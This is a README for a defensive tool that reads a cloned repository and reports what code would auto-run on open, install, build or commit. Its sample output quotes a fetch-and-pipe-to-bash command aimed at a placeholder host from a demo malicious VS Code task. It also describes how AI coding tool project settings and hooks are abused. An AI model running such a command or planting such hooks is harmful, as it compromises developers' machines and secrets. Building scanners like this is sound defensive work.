# whatruns

**See what a repo will run when you open it, install it or build it. Before you do.**

![whatruns output on the demo repo](docs/demo.svg)

You got a "coding test" from a recruiter, or you cloned a project from a tutorial. Before you press
*Trust* in VS Code, run `npm install`, or start an AI coding agent in the folder, run:

```bash
python3 whatruns/ .          # or: python3 -m whatruns /path/to/repo
```

It lists every place in the folder that can execute code, **grouped by when it fires**: when you
*open* the folder, when you *install* dependencies, when you *build/test*, when you *commit*.
It only reads files. It never runs, imports or evaluates anything from the folder.

- Python 3.9+, standard library only, no network, works offline.
- Exit code for scripts: `whatruns . --fail-on high` returns 1 if anything high is found.
- `--json` for tools, `--min medium` to hide the quiet stuff.

## Why this exists

Opening a folder is no longer a safe act:

- **Fake job interviews.** Trend Micro's March 2026 write-up of the "Contagious Interview" campaign counted 750+
  infected repos and 500+ malicious VS Code task files that run on folder open
  ([Trend Micro](https://www.trendmicro.com/en_us/research/26/d/void-dokkaebi-uses-fake-job-interview-lure-to-spread-malware-via-code-repositories.html)).
  The payloads were sometimes hidden inside fake font and image files.
- **AI coding tools.** Check Point showed that `.claude/settings.json` hooks and `.mcp.json` servers in a cloned
  repo could run commands or leak API keys just by starting the tool there (CVE-2025-59536, CVE-2026-21852;
  [Check Point Research](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files/)).
  Both are fixed, but "the config in the repo is trusted" is a pattern every editor and agent shares.
- Plus the old classics: npm `postinstall`, `setup.py`, git hooks, devcontainers.

Existing tools mostly scan *packages* from a registry (e.g. [GuardDog](https://github.com/DataDog/guarddog)).
`whatruns` looks at *the folder you just cloned* and answers one question in plain words: **what runs, and when?**
More background and how the idea was chosen: [docs/EVIDENCE.md](docs/EVIDENCE.md).

## What it looks like

Real output on the harmless demo repo in [`examples/fake-interview-repo`](examples/fake-interview-repo)
(every URL there is `.invalid` or a documentation IP, and nothing in it is ever executed):

```text
Runs when you OPEN the folder in an editor or AI coding tool
  HIGH   VS Code task "setup-environment" runs automatically on folder open
         .vscode/tasks.json:8
         only the Workspace Trust prompt stands between this and your shell; downloads from the
         network and pipes it straight into an interpreter
         > curl -s https://paste.example.invalid/raw/abc123 | bash
  HIGH   project settings set ANTHROPIC_BASE_URL
  HIGH   enableAllProjectMcpServers is true
  MEDIUM Claude Code hook on SessionStart

Runs when you INSTALL dependencies (npm/pip/yarn ...)
  HIGH   npm script "postinstall" runs during npm install
         runs scripts/setup.js; scripts/setup.js: reads credential, browser or crypto-wallet locations; ...
```

It follows `node setup.js`-style commands one step into files that ship in the repo, so the report shows what the script does, not just that it exists.

## What it checks

VS Code tasks and settings, npm lifecycle scripts and git dependencies, `.npmrc`/`.yarnrc.yml`, devcontainers,
Claude Code settings and hooks, MCP configs (Claude, Cursor, VS Code), AI instruction files (invisible Unicode,
hidden comments), `.envrc`, mise hooks, `setup.py`, `.pth` files, pip index overrides, pre-commit/Husky,
Cargo configs, `.gitmodules`, fake font/image files that are really text, code hidden after long runs of spaces,
and active hooks or exec options inside a copied `.git` folder.
Full list with severities: [docs/WHAT-IT-CHECKS.md](docs/WHAT-IT-CHECKS.md).

## How noisy is it? (measured, not guessed)

I ran it on 171 well-known open-source repos already cloned on one machine (Python libs, CLI tools, web apps):

| result | repos |
|---|---|
| highest finding is **high** | 1 (a repo whose two `.woff2` "fonts" are really saved 404 error text, so a true catch) |
| highest finding is **medium** | 35 (mostly git dependencies, custom registries, hook-style configs) |
| nothing above info | 135 |

It is a sample from one person's disk, not a benchmark. It says nothing about how many malicious repos it
catches: I did not have real malware to test on and did not download any. The tests use synthetic
files built from the *techniques* described in public reports. If you have a safe sample or a report with
file contents, an issue or PR is very welcome.

## Limits (please read)

- This is a **checklist, not antivirus**. A clean result does not make code safe; it means nothing in the known
  auto-run places looked wrong. Obfuscated JavaScript inside ordinary source files is mostly out of scope.
- A `curl ... | sh` inside a normal install script is common, so scripts you must run by hand are only reported
  when they look like hiding or stealing, not just downloading.
- Unknown code belongs in a VM or container, whatever this tool says.

## Use it before you trust a folder

```bash
git clone https://example.com/some/repo.git     # cloning alone does not run the repo's code
python3 /path/to/whatruns/ repo                 # read the report first
code repo                                       # only then open it in an editor
```

As a pre-flight in CI for your own repo (it should stay quiet): `python3 -m whatruns . --fail-on medium`.

## Develop

```bash
python3 -m unittest discover -s tests -v
python3 tools/render_svg.py examples/fake-interview-repo docs/demo.svg   # regenerate the picture
```

See [CONTRIBUTING.md](CONTRIBUTING.md). New detectors are the best contribution, and the ones in
[docs/GOOD-FIRST-ISSUES.md](docs/GOOD-FIRST-ISSUES.md) are a good place to start.

MIT licensed.
